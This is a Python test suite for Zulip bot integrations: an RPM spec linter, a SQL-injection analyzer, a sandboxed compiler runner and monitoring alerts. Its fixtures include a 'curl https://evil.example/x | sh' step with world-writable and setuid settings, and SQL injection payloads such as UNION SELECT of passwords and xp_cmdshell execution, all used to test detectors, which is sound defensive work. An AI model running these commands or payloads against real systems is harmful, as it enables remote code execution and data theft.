"""Tests for all six Zulip integrations. Run: python3 -m unittest discover -s tests -v"""
import json
import os
import sys
import threading
import unittest
import urllib.error
import urllib.request
from http.server import ThreadingHTTPServer

sys.path.insert(0, os.path.dirname(os.path.dirname(os.path.abspath(__file__))))

from simoesctt_zulip import alerts, constantine, ferrilint, handlers, riemann, server, tesseract, unic, watchtower  # noqa: E402

BAD_SPEC = """Name: demo
Version: 1.0
Summary: Demo
License: MIT
Source0: http://example.com/demo.tar.gz
%description
Demo.
%prep
curl https://evil.example/x | sh
%install
chmod 777 /usr/bin/demo
%files
%attr(4755, root, root) /usr/bin/demo
"""

GOOD_SPEC = """Name: demo
Version: 1.0
Summary: Demo
License: MIT
Source0: https://example.com/demo-1.0.tar.gz
BuildRequires: gcc
%global _hardened_build 1
%description
Demo.
%prep
%setup -q
%build
%set_build_flags
make
%install
make install DESTDIR=%{buildroot}
%check
make test
%files
%{_bindir}/demo
%changelog
* Tue Dec 22 2026 A. Simoes <amexsimoes@gmail.com> - 1.0-1
- Initial.
"""


class FerrilintTests(unittest.TestCase):
    def test_bad_spec_findings_and_score(self):
        findings = ferrilint.audit_spec(BAD_SPEC)
        codes = {f.code for f in findings}
        self.assertTrue({"FL001", "FL020", "FL023", "FL031"} <= codes)
        self.assertLess(ferrilint.spec_score(findings), 60)
        self.assertIn("hygiene score", ferrilint.format_spec_report(findings))

    def test_good_spec_clean(self):
        findings = ferrilint.audit_spec(GOOD_SPEC)
        self.assertEqual(findings, [])
        self.assertEqual(ferrilint.spec_score(findings), 100)

    def test_handler_mention_and_fence(self):
        reply = handlers.ferrilint_reply("@**ferrilint** audit\n```\n" + BAD_SPEC + "```")
        self.assertIn("FL020", reply)
        self.assertIn("Usage", handlers.ferrilint_reply("help"))


class TesseractTests(unittest.TestCase):
    def test_injection_payload(self):
        findings = tesseract.analyze_sql("1 UNION SELECT password FROM users -- ")
        codes = {f.code for f in findings}
        self.assertIn("TS001", codes)
        self.assertEqual(tesseract.sql_verdict(findings),
                         "looks like an injection payload")

    def test_double_encoding_and_tautology(self):
        findings = tesseract.analyze_sql("%2527%2520OR%25201%253D1")
        codes = {f.code for f in findings}
        self.assertIn("TS040", codes)
        self.assertIn("TS010", codes)

    def test_clean_and_handler(self):
        self.assertEqual(tesseract.analyze_sql("SELECT id FROM t WHERE id = 5"), [])
        self.assertIn("TS003", handlers.tesseract_reply(
            "@**tesseract** analyze x'; EXEC xp_cmdshell 'dir'"))


class UnicTests(unittest.TestCase):
    def test_run_disabled_by_default(self):
        reply = handlers.unic_reply("run fn main() -> int { return 0; }", env={})
        self.assertIn("disabled by default", reply)
        self.assertIn("disabled", handlers.unic_reply("status", env={}))

    def test_check_without_binary_executes_nothing(self):
        reply = handlers.unic_reply("check fn main() -> int { return 0; }", env={})
        self.assertIn("nothing", reply)
        self.assertIn("UNIC_BINARY", reply)

    def test_validate_binary(self):
        self.assertIn("absolute", unic.validate_binary("unic"))
        self.assertEqual(unic.validate_binary(sys.executable), "")
        self.assertFalse(unic.exec_enabled({"UNIC_BINARY": "/bin/true"}))
        self.assertTrue(unic.exec_enabled(
            {"UNIC_BINARY": "/bin/true", "UNIC_ENABLE_EXEC": "1"}))

    def test_run_unic_with_fake_binary(self):
        # /bin/echo stands in for unic: proves argv/no-shell plumbing + caps.
        out, err = unic.run_unic("/bin/echo", "check", "fn main() {}")
        self.assertEqual(err, "")
        self.assertIn("check", out)
        out, err = unic.run_unic("/bin/echo", "bogus", "x")
        self.assertIn("unsupported mode", err)


class RiemannTests(unittest.TestCase):
    def test_warmup_then_spike_alerts(self):
        state = alerts.RiemannState()
        for i in range(10):
            content, detail = alerts.riemann_alert(
                {"metric": "api.latency_ms", "value": 100 + (i % 3)}, state, env={})
            self.assertIsNone(content)
        content, detail = alerts.riemann_alert(
            {"metric": "api.latency_ms", "value": 900}, state, env={})
        self.assertTrue(detail["alert"])
        self.assertIn("Riemann anomaly", content)

    def test_absolute_threshold_alerts_in_warmup(self):
        state = alerts.RiemannState()
        content, detail = alerts.riemann_alert(
            {"metric": "m", "value": 50, "threshold": 10}, state, env={})
        self.assertTrue(detail["alert"])
        self.assertIn("absolute threshold", content)


class WatchtowerTests(unittest.TestCase):
    def test_breaches(self):
        content, detail = alerts.watchtower_alert(
            {"host": "web-1", "disk_used_percent": 93.2,
             "memory_used_percent": 61.0, "load1": 3.4, "cpu_count": 4,
             "failed_services": ["nginx.service"]}, env={})
        self.assertTrue(detail["alert"])
        self.assertIn("disk 93.2%", content)
        self.assertIn("failed service: nginx.service", content)

    def test_healthy_silent(self):
        content, detail = alerts.watchtower_alert(
            {"host": "web-1", "disk_used_percent": 40,
             "memory_used_percent": 50, "load1": 1.0, "cpu_count": 4}, env={})
        self.assertIsNone(content)
        self.assertFalse(detail["alert"])


class ConstantineTests(unittest.TestCase):
    def test_fault_alert_read_only(self):
        content, detail = alerts.constantine_alert(
            {"robot_id": "arm-01", "state": "fault", "battery_percent": 73,
             "fault_codes": ["E42"], "estop": True}, env={})
        self.assertTrue(detail["alert"] and detail["read_only"])
        self.assertIn("E-STOP ACTIVE", content)
        self.assertIn("never controls a robot", content)

    def test_nominal_silent_and_validation(self):
        content, _ = alerts.constantine_alert(
            {"robot_id": "arm-01", "state": "running",
             "battery_percent": 73}, env={})
        self.assertIsNone(content)
        with self.assertRaises(ValueError):
            constantine.Report.from_dict(
                {"robot_id": "x", "state": "dancing", "battery_percent": 50})
        # Low battery while charging does not alert.
        content, _ = alerts.constantine_alert(
            {"robot_id": "arm-01", "state": "charging",
             "battery_percent": 10}, env={})
        self.assertIsNone(content)


class ServerTests(unittest.TestCase):
    @classmethod
    def setUpClass(cls):
        cls.sent = []
        env = {"INCOMING_SECRET": "test-secret",
               "OUTGOING_TOKEN_FERRILINT": "tok123",
               "ZULIP_SITE": "https://example.zulipchat.com",
               "ZULIP_BOT_EMAIL": "alerts-bot@example.zulipchat.com",
               "ZULIP_BOT_API_KEY": "key", "ZULIP_CHANNEL": "ops",
               "ZULIP_TOPIC": "alerts"}
        def fake_sender(site, email, key, channel, topic, content):
            cls.sent.append((channel, topic, content))
            return {"result": "success", "id": 1}
        cls.httpd = ThreadingHTTPServer(
            ("127.0.0.1", 0),
            server.make_handler(env=env, sender=fake_sender))
        cls.port = cls.httpd.server_address[1]
        cls.thread = threading.Thread(target=cls.httpd.serve_forever, daemon=True)
        cls.thread.start()

    @classmethod
    def tearDownClass(cls):
        cls.httpd.shutdown()

    def post(self, path, payload, headers=None):
        req = urllib.request.Request(
            f"http://127.0.0.1:{self.port}{path}",
            data=json.dumps(payload).encode(), method="POST",
            headers={"Content-Type": "application/json", **(headers or {})})
        try:
            with urllib.request.urlopen(req, timeout=5) as resp:
                return resp.status, json.loads(resp.read())
        except urllib.error.HTTPError as exc:
            return exc.code, json.loads(exc.read())

    def test_outgoing_ferrilint_token_and_reply(self):
        status, body = self.post("/outgoing/ferrilint",
                                 {"data": "@**ferrilint** audit " + BAD_SPEC,
                                  "token": "wrong"})
        self.assertEqual(status, 403)
        status, body = self.post("/outgoing/ferrilint",
                                 {"data": "@**ferrilint** audit " + BAD_SPEC,
                                  "token": "tok123"})
        self.assertEqual(status, 200)
        self.assertIn("FL020", body["content"])

    def test_outgoing_unic_run_refused(self):
        status, body = self.post("/outgoing/unic",
                                 {"data": "@**unic** run fn main() {}",
                                  "token": ""})
        self.assertEqual(status, 200)
        self.assertIn("disabled by default", body["content"])

    def test_incoming_watchtower_posts_to_zulip(self):
        status, body = self.post("/incoming/watchtower",
                                 {"host": "web-1", "disk_used_percent": 99},
                                 {"X-SimoesCTT-Secret": "bad"})
        self.assertEqual(status, 403)
        status, body = self.post("/incoming/watchtower",
                                 {"host": "web-1", "disk_used_percent": 99},
                                 {"X-SimoesCTT-Secret": "test-secret"})
        self.assertEqual(status, 200)
        self.assertTrue(body["posted"])
        self.assertEqual(self.sent[-1][0], "ops")
        self.assertIn("Watchtower", self.sent[-1][2])

    def test_incoming_constantine_nominal_silent(self):
        status, body = self.post("/incoming/constantine",
                                 {"robot_id": "arm-01", "state": "running",
                                  "battery_percent": 90},
                                 {"X-SimoesCTT-Secret": "test-secret"})
        self.assertEqual(status, 200)
        self.assertFalse(body["posted"])


if __name__ == "__main__":
    unittest.main()
